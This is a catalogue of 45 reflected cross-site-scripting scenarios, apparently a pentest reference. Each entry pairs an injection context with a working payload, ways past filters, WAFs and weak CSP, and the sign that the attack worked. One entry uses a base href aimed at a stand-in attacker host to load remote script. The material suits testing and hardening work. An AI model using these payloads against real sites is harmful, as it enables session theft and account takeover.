# XSS — Reflected

> سيناريوهات مكتوبة بصيغة writeup مجرّد (بلا أسماء تطبيقات/شركات/دومين).
> كل سيناريو: **الموقف · الإشارة · النتيجة المتوقعة**.

1. **Quoted attribute, quotes unescaped.** A search term is echoed into `value="…"`. Sending `" autofocus onfocus=alert(1) x="` closes the attribute and adds a handler. Signal: the raw quote survives in the response. Expected: the handler fires on load, no click needed.
2. **Unquoted attribute.** The term lands in `class=term` without quotes. `x onmouseover=alert(1)` adds an event attribute. Signal: a space in the value starts a new attribute in the parsed DOM. Expected: execution on hover.
3. **Single-quoted attribute.** Only double quotes are escaped. `' onfocus=alert(1) autofocus='` breaks out. Signal: the single quote is raw. Expected: execution without interaction.
4. **Inside a script string.** The term is placed in `var q = "…";`. `";alert(1);//` closes the string and statement. Signal: the quote and semicolon are not escaped. Expected: JS execution in page context.
5. **Inside a JS object literal.** `{"q":"…"}` — a backslash payload `\";alert(1);//` escapes the escape. Signal: the backslash is not doubled. Expected: string termination and execution.
6. **HTML comment context.** The term is written inside `<!-- … -->`. `--><img src=x onerror=alert(1)>` closes the comment. Signal: `-->` appears raw. Expected: tag parsed outside the comment.
7. **Textarea context.** Inside `<textarea>…</textarea>`, `</textarea><script>alert(1)</script>` escapes. Signal: the closing tag is not encoded. Expected: a real script element in the DOM.
8. **Title context.** Inside `<title>`, `</title><svg onload=alert(1)>` breaks out. Signal: the literal `</title>` in the body. Expected: SVG load handler runs.
9. **href with javascript:.** A "return to" link puts the term in `href`. `javascript:alert(1)` is accepted. Signal: the scheme is not filtered to http/https. Expected: execution on click.
10. **src with data: URI.** `data:text/html,<script>alert(1)</script>` in an `src`. Signal: `data:` survives. Expected: script runs in an iframe/object context.
11. **style attribute.** The term lands in `style="color:…"`. `red;background:url(javascript:alert(1))` — legacy engines. Signal: the value is not CSS-escaped. Expected: execution in old engines, style injection elsewhere.
12. **Inside a style block.** Term inside `<style>`. `</style><script>alert(1)</script>`. Signal: the closing tag is raw. Expected: script parsed.
13. **SVG context.** Reflection inside an inline `<svg>`. `<svg><animate onbegin=alert(1)>`. Signal: SVG children allowed. Expected: execution on animation start.
14. **meta refresh content.** Term inside `<meta http-equiv="refresh" content="0;url=…">`. `0;url=javascript:alert(1)`. Signal: the value is unquoted or unescaped. Expected: navigation executes the scheme.
15. **iframe srcdoc.** `srcdoc="…term…"`. `"><script>alert(1)</script>`. Signal: srcdoc content is HTML by definition. Expected: execution inside the frame.
16. **Tag stripping, attributes kept.** `<script>` is removed but `on*` survives. `<img src=x onerror=alert(1)>`. Signal: the response contains the handler. Expected: execution when the image fails.
17. **Blacklist of "script" only.** `<scr<script>ipt>` is reassembled by the parser after removal. Signal: the stripped token leaves a valid tag. Expected: execution.
18. **Case variation.** `<ScRiPt>alert(1)</ScRiPt>` bypasses a case-sensitive regex. Signal: the mixed-case tag is echoed raw. Expected: HTML parsers are case-insensitive, so it runs.
19. **Null byte in tag.** `<scr%00ipt>alert(1)</scr%00ipt>`. Signal: the filter sees a different token than the parser. Expected: execution on engines that drop NUL.
20. **Double URL encoding.** `%253Cscript%253E` decodes twice somewhere in the chain. Signal: the second decode happens after the filter. Expected: raw tag in the response.
21. **Entity decode after filter.** The app escapes, then a template step decodes `&lt;` back. Signal: `&amp;lt;script&amp;gt;` in the raw body but `<script>` in the DOM. Expected: execution — verify in a browser, not by grep.
22. **UTF-7 charset.** Response declares `charset=utf-7`; `+ADw-script+AD4-` decodes to `<script>`. Signal: the charset header. Expected: execution in engines that honour it.
23. **Charset mismatch.** Header says `iso-8859-1`, meta says `utf-8`. A payload valid in one and mangled in the other slips past the filter. Signal: two different declarations. Expected: browser picks one and executes.
24. **CRLF in the parameter.** `%0d%0aContent-Length:0%0d%0a%0d%0a<script>…` splits the response. Signal: the header block contains the injected lines. Expected: response splitting → XSS/cache poisoning.
25. **Error page reflection.** The term appears in a stack-trace page with no escaping. Signal: the same payload in the 500 body. Expected: execution on a page users reach by accident.
26. **404 page reflection.** The path segment is echoed into the not-found page. Signal: `/x"><svg onload=…>` reflected. Expected: execution, often missed by scanners that only test 200s.
27. **Reflection into Location.** The term is copied into a redirect header. `%0d%0aX-XSS:…` or a `javascript:` target. Signal: the Location value contains the input. Expected: header injection or client-side execution.
28. **JSON reflected into a DOM sink.** The API returns `{"q":"…"}` and the page writes it with `innerHTML`. Signal: raw payload in JSON plus a sink in the same response's script. Expected: execution after the SPA renders.
29. **XML response, HTML content type sniffed.** Payload in an XML element, response served as `text/html`. Signal: missing `nosniff`. Expected: browser parses it as HTML and runs the script.
30. **Double reflection.** The value is echoed twice, and the second echo is inside an attribute. Signal: two occurrences with different escaping. Expected: the weaker context wins.
31. **Content-Disposition filename.** The term lands in `filename="…"`. `"<script>` in the header. Signal: raw quote in the header. Expected: header injection; some browsers render the filename.
32. **Set-Cookie reflection.** The term is stored in a cookie value that a later page prints. Signal: the cookie value is raw and the consumer page prints it. Expected: stored XSS via cookie (see stored).
33. **Truncation to a partial tag.** A length cap cuts the payload mid-tag, and the filter ran before truncation. Signal: `<img src=x onerror=ale` in the body with the closing `>` coming from the template. Expected: a valid handler after assembly.
34. **Attribute value with quotes encoded but `<` allowed.** `value="&quot;…&lt;svg onload=…&gt;"`. Signal: `<` survives inside the attribute. Expected: on some parsers the entity-decoded value re-parses — verify, do not assume.
35. **WAF blocks `<script>` only.** `<svg/onload=alert(1)>` passes. Signal: the block page appears only for the script tag. Expected: execution.
36. **WAF blocks `on\w+=`.** `<iframe srcdoc="<script>alert(1)</script>">` passes. Signal: the handler regex misses srcdoc. Expected: execution in the frame.
37. **WAF blocks spaces.** `<img/src=x/onerror=alert(1)>` uses slashes. Signal: the payload arrives with `/` separators. Expected: the HTML parser treats them as whitespace.
38. **CSP with unsafe-inline.** CSP exists but allows inline script. Signal: `script-src 'unsafe-inline'`. Expected: a raw reflection still executes; a scanner that only checks "CSP present" is wrong.
39. **CSP report-only.** `Content-Security-Policy-Report-Only` blocks nothing. Signal: the header name. Expected: execution happens; only a report is sent.
40. **CSP nonce reused.** The nonce is static across responses. Signal: the same nonce on two requests. Expected: an injected `<script nonce=…>` executes.
41. **base href injection.** The term lands in `<base href="…">`. A `//attacker/` value re-points every relative script. Signal: the base tag carries the input. Expected: the page loads the attacker's bundle.
42. **Angular/Vue template evaluation.** The term is inside `{{…}}` and the framework compiles it. `{{constructor.constructor('alert(1)')()}}`. Signal: the braces survive and the app is a client-side template. Expected: CSTI → execution.
43. **Markdown renderer passthrough.** User text goes through a Markdown renderer with raw HTML allowed. `[x](javascript:alert(1))` or `<img onerror>`. Signal: the rendered HTML contains the tag. Expected: execution.
44. **PDF/print view.** The term is rendered into a generated PDF with a JS-capable engine. Signal: `/JavaScript` in the PDF or an embedded action. Expected: execution when the PDF opens in a permissive viewer.
45. **Response header reflection into a page.** A header value (e.g. a locale or tracking id) is printed by the error template. Signal: the header value appears raw. Expected: execution via a header the WAF does not inspect.
